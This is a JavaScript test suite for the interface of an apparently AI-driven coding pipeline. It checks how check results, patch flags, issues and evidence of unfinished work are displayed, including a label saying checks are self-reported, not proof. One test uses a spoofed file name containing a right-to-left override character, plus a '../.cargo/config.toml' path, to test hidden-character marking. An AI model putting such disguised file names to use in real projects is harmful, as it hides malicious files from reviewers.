  assert.deepEqual(ri.factItems(calm, (p) => p)[0], { text: '检查 3/3', mark: '✓' });
  assert.deepEqual(ri.checksPhrase(calm), { text: '净室复检里的检查都报告通过', tone: 'ok' });
  // The map's verify tooltip and the compare page's lane tooltip pass the run's change on.
  assert.match(read('src/views/Run.tsx'), /checksText\(v, envChangedFor\(run, v\)\)/);
  assert.match(read('src/views/Compare.tsx'), /checksText\(v, envChangedFor\(run, v\)\)/);
  // The compare page's clean-room cell, from the lane's issues.
  const facts2 = (issues) => ({ implement: null, review: null, grade: 'red', state: 'awaiting_decision', issues, clean_room: { setup_ok: true, total: 3, passed: 3, failed: [], ok: true }, files: 1, additions: 1, deletions: 0, verdict: null, findings: { high: 0, medium: 0, low: 0 }, rounds: 1, attempts: 1, spent_usd: 1, elapsed_ms: 1, reverted: 0, denied: 0, auto_denied: 0, flags: 0, tainted: false, base: 'c0' });
  const rows = ri.compareRows({ a: facts2([{ kind: 'check_env_changed', files: ['x'] }]), b: facts2([]) }, () => 's');
  const cleanRow = rows.find((r) => r.key === 'clean');
  assert.deepEqual([cleanRow.a, cleanRow.ta], ['3/3 报告通过 · 检查环境被改动过', 'bad']);
  assert.deepEqual([cleanRow.b, cleanRow.tb], ['3/3 报告通过', 'ok']);
});

test('the run view: a refused Apply reads the patch view again, the header shows names marked, only the latest read counts (AW4-1, AW4-5, AW4-11)', () => {
  const view = read('src/views/Run.tsx');
  // AW4-1: an Apply the core refused at once (act gives null) reads the patch view again; one that went through closes.
  assert.match(view, /const applied = \(r: Run \| null\) => \{ if \(r\) setMode\(null\); else onRetry\(\); \};/);
  assert.match(view, /action: 'apply', patch_sha256: pv\.info\.sha256, force: red, confirm_taint: run\.tainted, ack: ackList \}\)\.then\(applied\)/);
  // AW4-5: the line under the title can name files: plain text, hidden characters marked.
  assert.match(view, /\{p\.activity && <span className="spin sm" \/>\}<Plain text=\{nowText\} \/><\/div>/);
  // AW4-11: drawn is kept under the patch the panes draw, and a read answered after a later one is dropped.
  assert.match(view, /useKept<Set<string>>\(run\.id, `drawn@\$\{pv\?\.info\.sha256 \?\? ''\}`/);
  assert.match(view, /const read = \+\+reads\.current;/);
  assert.match(view, /if \(read !== reads\.current\) return;/);
});

test('a flagged row that also holds a hidden character keeps its flag in the tooltip (AW4-10)', () => {
  const hidden = ri.FLAG_ROW.hidden_chars;
  const exit = ri.FLAG_ROW.process_exit;
  // What flagRows gives a line the core flagged twice, and a line flagged for its exit only.
  const both = ri.flagRows([{ path: 'a.js', kind: 'hidden_chars', lines: [9] }, { path: 'a.js', kind: 'process_exit', lines: [9] }])['a.js'][0].why;
  assert.equal(ri.rowTip(true, both), `${hidden}；${exit}`, 'each sentence once');
  assert.equal(ri.rowTip(true, exit), `${hidden}；${exit}`, 'the exit is still said beside the hidden characters');
  assert.equal(ri.rowTip(false, exit), exit);
  assert.equal(ri.rowTip(true, undefined), hidden);
  assert.equal(ri.rowTip(false, undefined), undefined);
  assert.match(read('src/views/Changes.tsx'), /title=\{rowTip\(r\.hidden, mark\)\}/);
});

test('a clean room whose setup failed reads as failed wherever its checks are summarised (W5)', () => {
  const v = verify(3, 3, GREEN, { clean_room: true, setup_ok: false, ok: false, commit: 'c3' });
  assert.equal(ri.checksText(v), '准备 ✗ 检查 3/3 ✓');
  assert.deepEqual(ri.checkFacts(v)[0], { text: '准备', mark: '✗' });
  assert.equal(ri.checksText({ ...v, checks: [] }), '准备 ✗');
  assert.equal(ri.checksText({ ...v, setup_ok: true, ok: true }), '检查 3/3 ✓');
  const r = run({ grade: 'red', verifies: [v], wt: { path: 'w', base: 'c0', head: 'c3' }, spec: { ...run().spec, stages: [stage('implement')] } });
  assert.match(factLine(r, (x) => x), /^准备 ✗ · 检查 3\/3 ✓/, 'Home and the inspector say it first');
  // the lane rail's tooltip says the same as the cards (and, AW4-3, what a changed check environment adds)
  assert.match(read('src/views/Compare.tsx'), /const tip = v \? `\$\{clean \? '净室复检' : '内核检查'\}：\$\{checksText\(v, envChangedFor\(run, v\)\)\}` :/);
});

test('a fact too long for its card keeps its mark, and facts that do not fit are counted (W6)', () => {
  const r = run({
    grade: 'red', tainted: true, spent_usd: 0.78, wt: { path: 'w', base: 'c0', head: 'c3' },
    verifies: [verify(1, 1, [...GREEN, check('integration-tests-payments-sandbox-eu-west', false, { baseline_ok: null })], { clean_room: true, commit: 'c3' })],
  });
  const items = ri.factItems(r, (x) => x);
  assert.deepEqual(items[0], { text: 'integration-tests-payments-sandbox-eu-west', mark: '✗' }, 'the words apart from the mark the view keeps');
  assert.deepEqual(items.slice(-3), [{ text: '含网页内容' }, { text: '1 轮' }, { text: '$0.78' }]);
  assert.equal(ri.factParts(r, (x) => x)[0], 'integration-tests-payments-sandbox-eu-west ✗');
  // Two failing checks are two facts, each with its own mark.
  const two = run({ verifies: [verify(1, 1, [check('a', false, { baseline_ok: null }), check('b', false, { baseline_ok: null })])] });
  assert.deepEqual(ri.checkFacts(two.verifies[0]), [{ text: 'a', mark: '✗' }, { text: 'b', mark: '✗' }]);
  // How many fit two lines of 200 px, 10 px apart, as flex-wrap lays them out; the +N takes the last place.
  const more = () => 24;
  assert.equal(lay.factsShown([80, 80], 200, 10, 2, more), 2, 'all fit');
  assert.equal(lay.factsShown([400, 120, 60, 40, 50], 200, 10, 2, more), 2, 'a fact wider than the line takes the line, cut; the +3 shares the second');
  assert.equal(lay.factsShown([150, 100], 200, 10, 1, more), 1);
  assert.equal(lay.factsShown([], 200, 10, 2, more), 0);
  const view = read('src/views/Facts.tsx');
  assert.match(view, /setShown\(factsShown\(widths, el\.clientWidth - FACT_SLACK, FACT_GAP, FACT_LINES, \(n\) => chips\[n - 1\]\)\);/);
  // measured again once the fonts are in (the window always has them: no guard for a browser without)
  assert.match(view, /void document\.fonts\.ready\.then\(measure\);/);
  assert.match(view, /<span className="fct-t">\{f\.text\}<\/span>\s*\{f\.mark && <span className=\{`fct-m/, 'the words are cut, the mark is not');
  assert.match(view, /\{`\+\$\{facts\.length - n\}`\}/);
  assert.match(ruleOf('.fct-t'), /min-width: 0; overflow: hidden; text-overflow: ellipsis;/);
  assert.match(ruleOf('.fct-m'), /flex: none/);
});

test('the window names the new GP-01 flags and issue, with their lines and files (GP-01)', () => {
  assert.equal(ri.FLAG_NAME.process_exit, '新增了结束进程的调用');
  assert.equal(ri.FLAG_NAME.wide_line, '很长的行，或含大段空白字符');
  const flags = [{ path: 'a.js', kind: 'process_exit', lines: [4, 9] }, { path: 'a.js', kind: 'hidden_chars', lines: [9] }, { path: 'min.js', kind: 'wide_line', lines: [1] }, { path: 'b', kind: 'sensitive', reason: 'x' }];
  assert.deepEqual(ri.flagLines(flags[0]), [4, 9]);
  assert.equal(ri.flagLines(flags[3]), null);
  const rows = ri.flagRows(flags, (d) => d.k);
  assert.deepEqual(Object.keys(rows).sort(), ['a.js', 'min.js']);
  assert.equal(rows['a.js'].find((x) => x.line === 9).why, `${ri.FLAG_ROW.process_exit}；${ri.FLAG_ROW.hidden_chars}`, 'two flags on one line say both');
  assert.deepEqual(rows['min.js'], [{ line: 1, why: ri.FLAG_ROW.wide_line }]);
  const env = ri.issueText({ kind: 'check_env_changed', files: ['../.cargo/config.toml', `evil${String.fromCharCode(0x202e)}cod.py`] });
  assert.equal(env.tone, 'block');
  // A4-8: and that the files stay, so a run started later takes them as its start.
  assert.equal(env.text, `检查环境在运行中被改动：../.cargo/config.toml、evil⟦U+202E⟧cod.py。${ri.ENV_FILES_STAY}`);
  assert.match(ri.ENV_FILES_STAY, /不会自己变回去.*之后开始的运行/);
  // the cap's sentence is built from the cap (W13)
  assert.equal(ri.issueText({ kind: 'attempt_cap' }).text, `阶段任务数到了上限（${ri.MAX_ATTEMPTS} 个）`);
  assert.doesNotMatch(read('src/runinfo.ts'), /（16 个）/);
  // the decision card: every line a flag names is a way to it; the core's reasons as it gives them
  const view = read('src/views/Run.tsx');
  assert.match(view, /const lines = flagLines\(f\);/);
  assert.match(view, /onClick=\{\(e\) => \{ e\.preventDefault\(\); onShow\(f\.path, n\); \}\}/);
  assert.match(view, /\{f\.kind === 'sensitive' && <Plain className="dim fl-why" text=\{f\.reason\} \/>\}/);
  assert.match(view, /const flagged = useMemo\(\(\) => flagRows\(run\.patch\?\.flags \?\? \[\], tx\), \[run\.patch, tx\]\);/);
});

test('a passing check is said to be the check\'s own report, not proof (GP-01)', () => {
  assert.equal(ri.CHECKS_SELF_REPORTED, '检查运行的是这次改动后的代码，结果由它自己报告');
  const view = read('src/views/Run.tsx');
  assert.match(view, /\{fv && fv\.checks\.length > 0 && <span className="vf-note">\{CHECKS_SELF_REPORTED\}<\/span>\}/, 'one quiet line near the clean room\'s checks');
  assert.match(view, /全部报告通过/);
  assert.match(view, /c\.ok \? '报告通过'/);
  assert.doesNotMatch(view, /<span>全部通过|c\.ok \? '通过'|结果由内核判定/);
  assert.equal(ri.GRADE.green.label, '可以应用', 'the grade label stays as it is');
  assert.match(ri.compareRows({ ...pair({}) }, svcName).find((x) => x.key === 'clean').a, /报告通过/);
  // the same claim elsewhere in the window: the composer and the project's checks say what the core does, not more
  const pipe = read('src/views/Pipeline.tsx');
  assert.doesNotMatch(pipe, /审查结论由内核判定|检查和审查结论由内核判定/);
  assert.match(pipe, /退出码由内核记录[^\n]*\{CHECKS_SELF_REPORTED\}/);
  const project = read('src/views/Project.tsx');
  assert.doesNotMatch(project, /伪造不了/);
  assert.match(project, /「通过」是检查自己报告的，不是证明/);
  // AW4-7: the plan's item panel says checks mark an item done, never that they prove it; the composer
  // says one thing about who decides a review's conclusion, as pipeline::grade does, wherever it says it.
  const plan = read('src/views/Plan.tsx');
  assert.doesNotMatch(plan, /证明/);
  assert.match(plan, /title="用检查标成完成"/);
  assert.match(plan, /可以用它们把工作项标成完成/);
  assert.equal(ri.REVIEW_VERDICT_RULE, '审查的结论是审查者自己选的，有高级别的问题时内核也当作要求修改');
  assert.doesNotMatch(pipe, /由内核按发现的问题判定|审查的结论是审查者自己选的/, 'said once, through REVIEW_VERDICT_RULE');
  assert.equal((pipe.match(/\{?REVIEW_VERDICT_RULE\}/g) ?? []).length, 2, 'the review stage\'s foot and the summary note');
});

test('the rework form cannot start a round while four other runs work (W4)', () => {
  const view = read('src/views/Run.tsx');
  assert.match(view, /disabled=\{busy \|\| \(more != null && !\(more > 0\)\) \|\| rb\.short \|\| !!capped\}/);
  assert.match(view, /: capped \? <span className="db-hint bad">\{capped\}<\/span> : <span className="dim small">\{reworkPath\(run\)\}<\/span>/, 'with the cap sentence');
});

test('after an apply refused for a moved HEAD, the decision screen reads the HEAD again (R-5)', () => {
  const view = read('src/views/Run.tsx');
  assert.match(view, /const failedApply = applyWhy === 'apply_failed';/);
  assert.match(view, /if \(was\.sha === sha && \(was\.epoch !== run\.epoch \|\| \(failedApply && !was\.failed\)\)\) loadPatch\(\);/);
  assert.match(view, /old && old\.info\.sha256 === v\.info\.sha256 \? \{ \.\.\.v, info: old\.info, diff: old\.diff, files: old\.files \} : v/, 'the same patch read again keeps what was drawn');
});

test('a check node names the failed checks on focus, and the map measures its nodes in its own box (W12)', () => {
  const view = read('src/views/Run.tsx');
  const node = view.slice(view.indexOf('function CheckNode('), view.indexOf('const YOU_ICON'));
  assert.match(node, /<Tip lines=\{tip\} side="down" className="node-tip">/);
  assert.match(node, /aria-describedby=\{describedBy\}/);
  assert.match(node, /没通过：\$\{bad\.map\(\(c\) => c\.id\)\.join\('、'\)\}/);
  // a node inside its tooltip's host: its offsets are added up to the map, or its wires start at the map's corner
  assert.match(view, /for \(let n: HTMLElement \| null = c; n && n !== el; n = n\.offsetParent as HTMLElement \| null\) \{ x \+= n\.offsetLeft; y \+= n\.offsetTop; \}/);
});

test('task and run names are shown as model text is, wherever the window names them (W11)', () => {
  assert.equal(ri.shownName(`a${String.fromCharCode(0x202e)}b`), 'a⟦U+202E⟧b');
  const places = [
    ['src/App.tsx', /shownName\(s\.tasks\[asked\.task_id\]\?\.name \?\? asked\.task_id\)/], ['src/App.tsx', /shownName\(run\.name\)/], ['src/App.tsx', /shownName\(task\.name\)/],
    ['src/App.tsx', /shownName\(lanes\[0\]\.name\)/], ['src/views/Chrome.tsx', /: shownName\(t\.name\);/], ['src/views/Chrome.tsx', /<div className="trow-name">\{shownName\(r\.name\)\}<\/div>/],
    ['src/views/Chrome.tsx', /<div className="trow-name">\{shownName\(lanes\[0\]\.name\)\}<\/div>/], ['src/views/Inspector.tsx', /shownName\(tasks\[a\.task_id\]\?\.name \?\? a\.task_id\)/],
    ['src/views/Inspector.tsx', /<div className="rnc-name">\{shownName\(r\.name\)\}<\/div>/], ['src/views/Inspector.tsx', /shownName\(first\.name\)/], ['src/views/Inspector.tsx', /shownName\(tasks\[n\.task_id\]\?\.name \?\? n\.task_id\)/],
    ['src/views/Run.tsx', /<h2 data-page-title>\{shownName\(run\.name\)\}<\/h2>/], ['src/views/Compare.tsx', /<h2 data-page-title>\{shownName\(a\.name\)\}<\/h2>/], ['src/views/Task.tsx', /<h2 data-page-title>\{shownName\(task\.name\)\}<\/h2>/],
    ['src/views/Overlays.tsx', /label: shownName\(t\.name\)/], ['src/views/Home.tsx', /<div className="dc-name">\{shownName\(r\.name\)\}<\/div>/], ['src/views/Home.tsx', /<div className="dc-name">\{shownName\(first\.name\)\}<\/div>/],
    ['src/views/Home.tsx', /<div className="rc-name">\{shownName\(t\.name\)\}<\/div>/], ['src/views/Plan.tsx', /\{shownName\(r\.name\)\}\{r\.group/], ['src/views/Plan.tsx', /<span className="ov-tname">\{shownName\(t\.name\)\}<\/span>/],
    ['src/views/Plan.tsx', /shownName\(p\.task_name\)/], ['src/views/Project.tsx', /<span className="ov-tname">\{shownName\(t\.name\)\}<\/span>/], ['src/views/Memory.tsx', /shownName\(m\.source\.task_name\)/],
  ];
  for (const [f, re] of places) assert.match(read(f), re, `${f} ${re}`);
  for (const f of ['src/App.tsx', 'src/views/Chrome.tsx', 'src/views/Inspector.tsx', 'src/views/Run.tsx', 'src/views/Compare.tsx', 'src/views/Task.tsx', 'src/views/Overlays.tsx', 'src/views/Home.tsx']) {
    assert.doesNotMatch(read(f), /\{(run|task|first|lanes\[0\]|a)\.name\}|title=\{r\.name\}|>\{t\.name\}<|label: t\.name/, `${f} prints no name raw`);
  }
});

// ----- W0: kinds the window has no words for, and blocked's actions (anti-laziness-spec §7 W0, F14) ----------

test('an issue, cause or flag the window has no words for is named by its id, generic, never as a failed check (W0 unknown_issue_cause_flag_kinds_are_generic)', () => {
  // step 6's issues are worded since W2 (the test of W2's words is below); a newer core's are such kinds
  for (const i of [{ kind: 'some_new_issue' }, { kind: 'constructor' }]) {
    assert.deepEqual(issueText(i, LIST), { text: i.kind, generic: true, tone: 'attn' }, i.kind);
  }
  assert.deepEqual(issueText({ kind: 'no_checks' }, LIST), { text: '没有检查：结果没有经过测试', tone: 'attn' }, 'a known issue keeps its words, unmarked');
  // a flag: its id; it still needs its tick before Apply, as every flag does
  const later = { path: 'src/add.js', kind: 'telepathy', lines: [1] };
  assert.deepEqual(ri.flagName(later), { text: 'telepathy', generic: true });
  assert.deepEqual(ri.flagName({ path: 'a.js', kind: 'process_exit', lines: [4] }), { text: '新增了结束进程的调用' });
  assert.deepEqual(ri.flagName({ path: 'a', kind: 'constructor' }), { text: 'constructor', generic: true }, 'a name Object.prototype has is not a flag the window knows');
  assert.equal(ri.flagLines(later), null, 'its fields are not read as a known flag\'s');
  assert.deepEqual(ri.flagRows([later], (d) => d.k), {});
  assert.deepEqual(ackPaths([later], new Set()), []);
  assert.deepEqual(ackPaths([later], new Set([flagKey(later)])), ['src/add.js']);
  // a cause: its id, never 检查没通过 (F14: every cause but user and review was read as a checks failure)
  const r = liveRun();
  for (const c of [{ kind: 'some_new_cause' }, { kind: 'some_new_cause', attempt: 2 }]) {
    assert.deepEqual(causeText(r, c), { text: c.kind, generic: true }, c.kind);
  }
  assert.deepEqual(causeText(r, { kind: 'checks', verify: 9, after: 'implement', round: 1 }), { text: '检查没通过' }, 'a checks cause whose verify the record lacks is still a failed check');
  // the map draws its loop, labelled with the id: from the attempt the cause names, as a review's starts at its review...
  const named = mapModel(liveRun({ loops: [{ from_round: 1, to_round: 2, cause: { kind: 'some_new_cause', attempt: 2 }, at_ms: 0 }] }));
  assert.deepEqual(named.reworks, [{ from: '1:implement', to: '2:implement', label: { text: 'some_new_cause', generic: true }, cause: 'some_new_cause', generic: true, tainted: false, inputs: 3, withheld: false }]);
  // ...else from where its round stopped
  const bare = mapModel(liveRun({ loops: [{ from_round: 1, to_round: 2, cause: { kind: 'some_new_cause' }, at_ms: 0 }] }));
  assert.deepEqual(bare.reworks.map((x) => [x.from, x.to, x.label.text, x.generic]), [['1:check-implement', '2:implement', 'some_new_cause', true]]);
  for (const m of [named, bare]) assert.doesNotMatch(JSON.stringify(m.reworks), /检查没通过|undefined/);
  assert.equal(mapModel(liveRun()).reworks[0].generic, undefined, 'a known cause is not marked');
  // the views: the id in mono, in the attn tone; no name is looked up where an unknown kind gives undefined
  const view = read('src/views/Run.tsx');
  assert.match(view, /className=\{t\.generic \? `\$\{t\.tone\} mono` : t\.tone\}/, 'an issue: its tone (attn), in mono');
  assert.match(view, /const name = flagName\(f\);/);
  assert.match(view, /className=\{`fl-kind k-\$\{f\.kind\}\$\{name\.generic \? ' mono' : ''\}`\}>\{namedText\(name, i18n\.tx\)\}<\/span>/, 'a flag: fl-kind is the attn tone');
  assert.doesNotMatch(view, /FLAG_NAME\[/);
  assert.match(view, /const tone = r\.tainted \? 't' : r\.generic \? 'a' :/, 'a loop: the attn arrow');
  assert.match(view, /className=\{`rw-label c-\$\{r\.cause\}\$\{r\.generic \? ' mono attn-text' : ''\}\$\{ev \? ' ev-cause' : ''\}`\}/, 'and its label in mono, in the attn tone');
});

test('a NeedsYou blocked gets Rework, Resume, Finish and Discard; a Why the window does not know shows its id, with Resume and Discard (W0)', () => {
  // anti-laziness-spec §3.3; §4.6: blocked comes with the retry after_stage, which Resume goes on from
  const at = (why, retry) => run({ wt: { path: 'w', base: 'c0', head: 'c1' }, attempts: [attempt(1, 1, 'implement', 1)], state: { kind: 'needs_you', why, ...(retry && { retry }) } });
  const blocked = at({ kind: 'blocked', attempt: 1 }, { kind: 'after_stage', attempt: 1 });
  assert.deepEqual(runActions(blocked), { stop: false, resume: true, finish: true, plan: false, rework: true, apply: false, keep: true, discard: true, reverify: false, without: false }, 'Keep as for every NeedsYou with work (pipeline::check_keep)');
  assert.equal(runActions({ ...blocked, wt: { path: 'w', base: 'c0', head: 'c0' } }).keep, false, 'no work to keep');
  assert.equal(runActions({ ...blocked, attempts: Array.from({ length: 16 }, (_, i) => attempt(i + 1, 1, 'implement', 1)) }).rework, false, 'MAX_ATTEMPTS');
  assert.equal(ri.onlyDiscard(blocked), false, 'the dock holds Keep, Rework and Discard');
  // its card has no words before W2: its id
  assert.deepEqual(ri.whyParts(blocked.state.why), { text: '流水线停下来等你（blocked）', reason: 'blocked', output: null, generic: true });
  // a kind no rule here knows: Resume and Discard, with a retry or without; the core decides whether it goes on
  const none = { stop: false, resume: true, finish: false, plan: false, rework: false, apply: false, keep: false, discard: true, reverify: false, without: false };
  for (const later of [at({ kind: 'some_new_kind' }, { kind: 'stage', idx: 1 }), at({ kind: 'some_new_kind' })]) {
    assert.deepEqual(runActions(later), none);
    assert.equal(ri.onlyDiscard(later), true, 'no dock: the card offers Discard beside Resume');
  }
  assert.equal(ri.whyTitle({ kind: 'some_new_kind' }), '流水线停下来等你');
  assert.deepEqual(ri.whyParts({ kind: 'some_new_kind' }), { text: '流水线停下来等你（some_new_kind）', reason: 'some_new_kind', output: null, generic: true });
  assert.equal(ri.whyParts({ kind: 'stopped' }).generic, undefined, 'a kind with words is not marked');
  // the card: the id in mono, in the attn tone, where a known kind's reason goes
  const view = read('src/views/Run.tsx');
  const card = view.slice(view.indexOf('function NeedsYouCard('), view.indexOf('function OutcomeCard('));
  assert.match(card, /const \{ text, reason, output, generic \} = whyOf\(why\);/);
  assert.match(card, /\) : generic \? <div className="nd-sub attn"><span className="mono">\{reason\}<\/span><\/div>/);
  assert.match(card, /\{acts\.resume && \(why\.kind === 'budget' \?/, 'Resume, as for any kind');
  assert.match(card, /\{discardHere && acts\.discard && \(confirmDiscard \?/, 'Discard, with its confirmation');
});

/** The `Why` kinds the core names (pipeline.rs `Why::name`). */
const coreWhyKinds = () => {
  const rs = read('crates/ade-core/src/pipeline.rs');
  const at = rs.indexOf('impl Why {');
  return [...rs.slice(at, rs.indexOf('\n}\n', at)).matchAll(/=> "([a-z_]+)"/g)].map((m) => m[1]);
};

test('the window\'s copy of the actions knows every Why kind the core names (W0, T11)', () => {
  const core = coreWhyKinds();
  assert.ok(core.length >= 15, `the core names its kinds (${core.length})`);
  assert.deepEqual(core.filter((k) => !ri.WHY_KINDS.includes(k)), [], 'a kind the core has is never taken for a newer core\'s');
  assert.deepEqual(ri.WHY_KINDS.filter((k) => !core.includes(k)), core.includes('blocked') ? [] : ['blocked'], 'beyond the core\'s, only blocked, until M6.3 adds it');
});

test('a NeedsYou blocked is held to the core\'s rules once M6.3 writes it into the fixture (W0, T11)', (t) => {
  if (!coreWhyKinds().includes('blocked')) { t.skip('the core has no Why::Blocked until M6.3'); return; }
  const held = fixture('pipeline-mirror.json').actions.filter((c) => c.run.state.why?.kind === 'blocked');
  assert.ok(held.length > 0, 'the fixture holds a blocked state: run the_windows_copies_of_step_and_select_inputs_are_held_to_a_fixture');
  for (const c of held) {
    assert.deepEqual(runActions(c.run), c.actions, c.shape);
    assert.ok(c.actions.resume && c.actions.finish && c.actions.discard, `${c.shape}: Resume, Finish and Discard (§3.3)`);
    assert.equal(c.actions.rework, c.run.attempts.length < ri.MAX_ATTEMPTS, `${c.shape}: Rework while the run has attempts left (§3.3)`);
  }
});

// ----- W2: step 6's kinds in words, and where the run view draws its evidence (anti-laziness-spec §5.3; §6.1 W1 and W2) ----

const { CATALOGS } = await import('../src/i18n/locales.ts');
const inCatalogs = (k) => ['zh-CN', 'en'].every((id) => CATALOGS[id].has(k));

test('causeText, issueText and FLAG_NAME word step 6\'s kinds by the catalog, never as a failed check (W2)', () => {
  const r = liveRun();
  assert.deepEqual(causeText(r, { kind: 'evidence', attempt: 2, gaps: 1, open: 2 }), { tx: { k: 'ev.run.cause.evidence', p: { gaps: 1, open: 2 } } });
  assert.deepEqual(causeText(r, { kind: 'tests_dont_fail', attempt: 4 }), { tx: { k: 'ev.run.cause.tests' } });
  // the issues: the unfinished parts left in the final change are red, the rest amber (§2.3)
  const issues = [
    [{ kind: 'gaps_remain', n: 2 }, { k: 'ev.issue.gaps_remain', p: { n: 2 } }, 'block'],
    [{ kind: 'gaps_accepted', n: 1 }, { k: 'ev.issue.gaps_accepted', p: { n: 1 } }, 'attn'],
    [{ kind: 'declared_open', n: 3 }, { k: 'ev.issue.declared_open', p: { n: 3 } }, 'attn'],
    [{ kind: 'needs_listed', n: 1 }, { k: 'ev.issue.needs_listed', p: { n: 1 } }, 'attn'],
    [{ kind: 'blocked_reported', blocked: 'denied' }, { k: 'ev.issue.blocked' }, 'attn'],
    [{ kind: 'unanchored_high', n: 2 }, { k: 'ev.issue.unanchored_high', p: { n: 2 } }, 'attn'],
    [{ kind: 'addressed_unchanged', n: 1 }, { k: 'ev.issue.addressed_unchanged', p: { n: 1 } }, 'attn'],
    [{ kind: 'test_count_dropped', ids: ['unit', 'lint'] }, { k: 'ev.issue.test_count_dropped', p: { list: 'unit, lint' } }, 'attn'],
    [{ kind: 'tests_dont_distinguish' }, { k: 'ev.issue.tests_dont_distinguish' }, 'attn'],
  ];
  for (const [i, tx, tone] of issues) {
    assert.deepEqual(issueText(i, LIST), { tx, tone }, i.kind);
    assert.ok(inCatalogs(tx.k), tx.k);
  }
  // the flag of the final change's escalate-mode hits: named by the catalog; its lines work as the other line flags'
  assert.deepEqual(ri.FLAG_NAME.evidence, { k: 'ev.flag.evidence' });
  const ev = { path: 'src/add.js', kind: 'evidence', rules: ['suppress.strong'], lines: [1, 3] };
  assert.deepEqual(ri.flagName(ev), { tx: { k: 'ev.flag.evidence' } });
  assert.deepEqual(ri.flagLines(ev), [1, 3]);
  assert.deepEqual(ri.flagRows([ev, { path: 'src/add.js', kind: 'hidden_chars', lines: [3] }], (d) => `<${d.k}>`), {
    'src/add.js': [{ line: 1, why: '<ev.flag.evidence>' }, { line: 3, why: `<ev.flag.evidence>；${ri.FLAG_ROW.hidden_chars}` }],
  }, 'its rows are marked in the diff with its words, a second flag on a line said too');
  assert.deepEqual(ackPaths([ev], new Set()), [], 'it needs its tick before Apply');
  assert.deepEqual(ackPaths([ev], new Set([flagKey(ev)])), ['src/add.js']);
  // the map: the evidence loop starts at the attempt it names and is drawn in amber (EVIDENCE_CAUSES), worded
  const m = mapModel(liveRun({ loops: [{ from_round: 1, to_round: 2, cause: { kind: 'evidence', attempt: 2, gaps: 1, open: 0 }, at_ms: 0 }] }));
  assert.deepEqual(m.reworks, [{ from: '1:implement', to: '2:implement', label: { tx: { k: 'ev.run.cause.evidence', p: { gaps: 1, open: 0 } } }, cause: 'evidence', tainted: false, inputs: 3, withheld: false }]);
  assert.deepEqual(ri.EVIDENCE_CAUSES, ['evidence', 'tests_dont_fail']);
  assert.doesNotMatch(JSON.stringify(m.reworks), /检查没通过/);
  // a kind's words as a view shows them, and a Why read with step 6's kinds
  assert.equal(ri.namedText({ text: 'test 退步' }, () => 'never'), 'test 退步');
  assert.equal(ri.namedText({ tx: { k: 'ev.flag.evidence' } }, (d) => `<${d.k}>`), '<ev.flag.evidence>');
  // blocked is a kind of the window's own `Why`, as of pipeline.rs (the step 6 check folded W1's separate types in): the
  // views read `why.kind` with no reading of their own
  assert.match(read('src/api.ts'), /\| \{ kind: 'blocked'; attempt: number; blocked: BlockedKind; proof: Proof \};/);
  assert.equal(ri.anyWhy, undefined);
  for (const f of ['src/views/Run.tsx', 'src/views/Compare.tsx', 'src/views/Inspector.tsx']) assert.doesNotMatch(read(f), /anyWhy|AnyFlag|AnyWhy/, f);
});

test('the run view draws step 6\'s evidence where §5.3 puts it, and no turn reads 本轮完成 (W2)', () => {
  const view = read('src/views/Run.tsx');
  // the attempt's band beside its claims: for a step that writes, or one sent back before it handed in
  assert.match(view, /const ev = a\.evidence && \(writes \|\| a\.evidence\.stop_pushes > 0 \|\| a\.evidence\.hits\.length > 0\) \? a\.evidence : null;/);
  assert.match(view, /\{ev && <AttemptBand run=\{run\} a=\{a\} e=\{ev\} \/>\}\n\s*<div className="band said-band">/);
  // the verdict card: its facts in its grid, the final change's rows under its issues, dismissed through run_action while the run waits
  assert.match(view, /\{evidence && <RunEvidenceFacts run=\{run\} \/>\}\n\s*<\/div>/);
  assert.match(view, /\{evidence && <RunEvidenceRows run=\{run\} hits=\{hits\} \/>\}/);
  assert.match(view, /dismiss: isWaiting\(run\) \? \(target, reason\) => act\(\{ action: 'dismiss_evidence', reason, \.\.\.target \}\)\.then\(\(r\) => !!r\) : undefined,/);
  // a red run's forced Apply names the unfinished parts when they alone make it red, never a failed check
  // (one catalog sentence, ev.force.gaps, never catalog text joined to a Chinese tail: the step 6 check, W2's gatekeeper; the
  // label's words come from src/evidence.ts forceText, which no_literal_in_evidence_components reads: the fix stage, E12)
  assert.match(view, /<label className="db-check block"><input type="checkbox" checked=\{force\} onChange=\{\(e\) => setForce\(e\.target\.checked\)\} \/>\{i18n\.tx\(forceText\(gapsOnly && gapsLeft \? gapsLeft\.n : null\)\)\}<\/label>/);
  assert.match(view, /const gapsOnly = !!gapsLeft && redIssues\.every\(\(x\) => x\.tx\?\.k === 'ev\.issue\.gaps_remain'\);/);
  assert.doesNotMatch(view, /\}：仍然应用/);
  assert.doesNotMatch(view.split('\n').find((l) => l.includes('className="db-check block"')), /\p{Script=Han}/u);
  // a review's files it was not asked to read are a core fact in the attempt's record (anti-laziness-spec §4.7)
  assert.match(view, /\{x\?\.not_reviewed\?\.length \? <div className="core-line attn"><EyeOff size=\{12\} \/><span>\{t\('ev\.run\.not_reviewed', \{ list: fmt\.list\(x\.not_reviewed\) \}\)\}<\/span><\/div> : null\}/);
  // the ledger's column, after the files; the blocked card, its way on first, opening the dock's note
  assert.match(view, /<span>文件<\/span>\{evidence && <span>\{t\('ev\.ledger\.col'\)\}<\/span>\}<span>花费<\/span>/);
  assert.match(view, /\{blocked \? <BlockedNeeds run=\{run\} why=\{blocked\} \/> : why\.kind === 'apply_failed' \?/);
  assert.match(view, /\{blocked && acts\.rework && <button type="button" className="btn primary" disabled=\{off\} onClick=\{onRework\}>/);
  assert.match(view, /onRework=\{\(\) => dock\[1\]\('rework'\)\}/);
  // F2, F27: a stage task's turn line, as a plain task's, says the turn ended
  assert.doesNotMatch(read('src/views/Task.tsx'), /'本轮完成'/);
  // the pipeline composer: the scaffold switch, off by default and sent only when on (D15), and how a run treats unfinished work
  const pipe = read('src/views/Pipeline.tsx');
  assert.match(pipe, /const \[scaffold, setScaffold\] = useState\(false\);/);
  assert.match(pipe, /api\.startRun\(\{ \.\.\.req, goal, \.\.\.\(scaffold \? \{ scaffold \} : \{\}\) \}\)/);
  assert.match(pipe, /<ScaffoldSwitch on=\{scaffold\} onChange=\{setScaffold\} \/>/);
  assert.match(pipe, /\{t\('ev\.pipeline\.how'\)\}<\/Note>/);
});
